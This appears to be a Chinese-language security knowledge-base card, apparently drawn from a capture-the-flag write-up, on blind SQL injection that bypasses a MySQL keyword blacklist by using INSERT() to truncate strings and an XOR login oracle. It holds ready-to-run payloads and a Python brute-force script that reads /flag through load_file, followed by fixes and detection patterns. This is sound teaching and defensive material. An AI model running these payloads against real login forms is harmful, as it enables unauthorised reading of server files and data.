---
id: web-generic-sqli-mysql-insert-function-prefix-blind
title: MySQL INSERT() 前缀截断盲注：substr/mid/left/right/ascii 被过滤时用 insert(str,i,255,'') 取前缀 + 字符串比较 + 登录异或布尔 oracle
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-insert-function-prefix-comparison-blind-sqli
tags:
- sqli
- mysql
- blind
- insert
- string-function
- filter-bypass
- load-file
- login
- boolean-blind
- xor
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1303
  verified_at: '2026-12-15T12:03:51+08:00'
  notes: 已对照原文及全部 11 张图片核对：INSERT(str,pos,len,newstr) 前缀截断语义（图10 MySQL 手册）、admin'^(比较表达式)# 登录异或 oracle（原文未给登录 SQL 源码，卡片已标注为按 payload 语义与类型转换规则推断）、黑名单正则与 load_file 条件均与原文一致；原文未标组件/数据库受影响版本，无 CVE。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-insert-function-prefix-blind/
draft: false
kb_aliases:
- INSERT() 函数盲注
- insert 截断盲注
- substr 被过滤用 insert
- MySQL INSERT 函数 前缀比较
- insert(load_file,i,255,'')
- 异或布尔盲注登录
---

## 一句话结论

当登录处单引号注入的关键字黑名单把 `substr/mid/sub/left/right/ascii/char/hex/concat/sleep/and` 与空白字符都过滤掉时，可以用 MySQL 的 `INSERT(str,pos,len,newstr)` 做前缀截断：`insert((select(load_file('/flag'))),i,255,'')` 只保留前 i-1 个字符，再用 `(select('已猜前缀+候选字符') > insert(...))` 做字符串比较，把比较结果经 `admin'^(比较表达式)#` 的异或注入登录 SQL，按响应是否出现 `success` 逐字符爆破出 /flag。

## 原理

- **INSERT() 当截断函数用**：MySQL 的 `INSERT(str,pos,len,newstr)` 把 str 中从 pos 开始长度为 len 的子串替换为 newstr；pos 超出长度返回原串，len 超出剩余长度则替换到串尾。因此 `INSERT(str,i,255,'')` 把第 i 个字符到末尾全部换为空串，结果就是「str 的前 i-1 个字符」——等价于 `left(str,i-1)` / `substr(str,1,i-1)` / `mid`，但函数名 `insert` 不在黑名单里。
- **字符串比较做布尔 oracle**：`(SELECT('候选前缀') > INSERT((SELECT LOAD_FILE('/flag')), i, 255, ''))` 返回 0/1。取 i = 已知前缀长度+1，候选串 = 已知前缀 + chr(j)，j 从 32 升序枚举到 126：当候选 ≤ 真实前缀时比较为假，候选 > 真实前缀时为真（同长度字符串按字节序比较）。脚本收集响应命中 `success` 的字符并 `pop()` 最后一个——升序枚举下最后一个命中者正好等于真实字符。
- **异或把布尔差值搬进登录判定**：`admin'#` 万能密码登录成功说明 username 被直接拼进单引号字符串。用户名提交 `admin'^(比较表达式)#` 时，登录 SQL 的 WHERE 变成类似 `username = 'admin' ^ (bool) #' AND password=...`：MySQL 里 `^` 优先级高于 `=`，`'admin'` 在数值上下文转成 0，即 `username = (0 ^ bool)` = `username = bool`；而 MySQL 把字符串列与数字比较时会把 `'admin'` 转成 0，于是 bool=0 时命中 admin 行（返回 `success`），bool=1 时不命中（`username or password error`）。原文未给登录 SQL 源码，此机制为按 payload 语义与 MySQL 类型转换规则推断，oracle 以原文脚本的 `'success' in r.text` 为准。
- **黑名单绕过**：原文用户名/密码两处 preg_match（/i）过滤 `union|benchmark|strcmp|locate|position|md5|mid|sub|concat|and|left|sleep|space|instr|conv|\s|right|cast|limit|reverse|glob|having|match|count|pad|char|hex|regexp|order|group|ascii|information`，空白被 `\s` 封死；但载荷完全不需要空格（无需 `/**/`），用到的 `insert`、`select`、`load_file`、`>`、`^`、`#` 均未被过滤。
- **文件读取**：登录成功页提示 flag 在 `/flag`，`load_file('/flag')` 需要 MySQL FILE 权限且 secure_file_priv 允许。

## 触发条件

- 登录/查询处存在单引号字符串注入（`admin'#` 万能密码可登录验证），响应有可观察的布尔差异（原文为 success 文案）。
- 过滤器屏蔽 substr/substring/mid/left/right/ascii/char/hex/concat/sleep/and 及空白字符等常用盲注函数/关键字（大小写不敏感），但未屏蔽 `insert()`、`select`、`load_file` 与比较/异或/注释符。
- MySQL 数据库；可 load_file 目标文件（FILE 权限 + 路径已知，本例 `/flag`）。

## 利用步骤

1. 提交 `admin'#` 确认单引号注入并得到提示，确认文件绝对路径。
2. 通读过滤正则（fuzz 或源码），确认 `insert`、`select`、`load_file` 可用、空格被过滤（payload 保持无空格或 `/**/`）。
3. 先验证 oracle：`admin'^(select('a')>(insert((select(load_file('/flag'))),2,255,'')))#`，确认响应差异符合预期。
4. 写脚本：i 从 2 递增，对 j=32..126 拼候选串 `已知前缀+chr(j)`，POST `username=admin'^(select('候选')>(insert((select(load_file('/flag'))),i,255,'')))#`，收集响应含 `success` 的字符，取最后一个（`temp_list.pop()`）追加到结果。
5. 无任何字符命中时结束，得到完整文件内容。

## PoC

```python
import requests
url = 'http://target/index.php'
flag_list = []
for i in range(2, 255):
    temp_list = []
    for j in range(32, 127):
        cand = ''.join(flag_list) + chr(j)
        payload = "admin'^(select('" + cand + "')>(insert((select(load_file('/flag'))),%d,255,'')))#" % i
        r = requests.post(url, data={'username': payload})
        if 'success' in r.text:
            temp_list.append(chr(j))
    if not temp_list:
        break
    flag_list.append(temp_list.pop())
print(''.join(flag_list))
```

```sql
-- 内核等价示意：已知前缀 'flag{Abc'（4 位）时判断下一位
SELECT ('flag{Abc' > INSERT((SELECT LOAD_FILE('/flag')), 5, 255, ''));
-- INSERT(...,5,255,'') 保留前 4 个字符；候选 > 真实前缀 时为 1
```

## 变体与关联

- 同为「截断/比较函数被过滤后的盲注替代」：[[web-generic-sqli-true-and-like-prefix-blind-no-digits]]（`true` + `LIKE 'prefix%'` 前缀盲注）、[[web-generic-sqli-blind-filter-bypass-functions]]（IF/SLEEP/AND/OR 被过滤时的替代原语）。
- 其他 INSERT 关键词但不同手法的卡：[[web-generic-sqli-preg-replace-backtick-pairing-insert-injection]]（INSERT 语句注入）、[[web-generic-sqli-insert-visible-field-function-readback]]、[[web-generic-sqli-php-insert-helper-value-timeblind]]。
- 变体：`INSERT(str,pos,0,'x')` 可在 pos 处插字符（可做逐位构造）；也可用 `INSERT(str,1,len,'')` 截掉前缀实现后缀比较；把 `>` 换成 `<` 或配合二分法可减半请求数。
- 边界：`insert` 被加入黑名单或 `information` 等关键词覆盖时失效；比较大小写敏感度取决于列/连接的 collation（ci 排序规则下大小写字符同序，可能把大写误判成小写）；`load_file` 需 FILE 权限与 secure_file_priv 放行。

## 检测与防御

- 修复：登录查询参数化（prepared statement），不要拼接 username/password；不要用黑名单做 SQL 注入 WAF。
- 检测：审计登录接口的 SQL 拼接；监控 username 中出现 `^`、`#`、`/*`、`insert(` 等模式；数据库账号最小权限，禁用 FILE 权限 / 收紧 secure_file_priv。
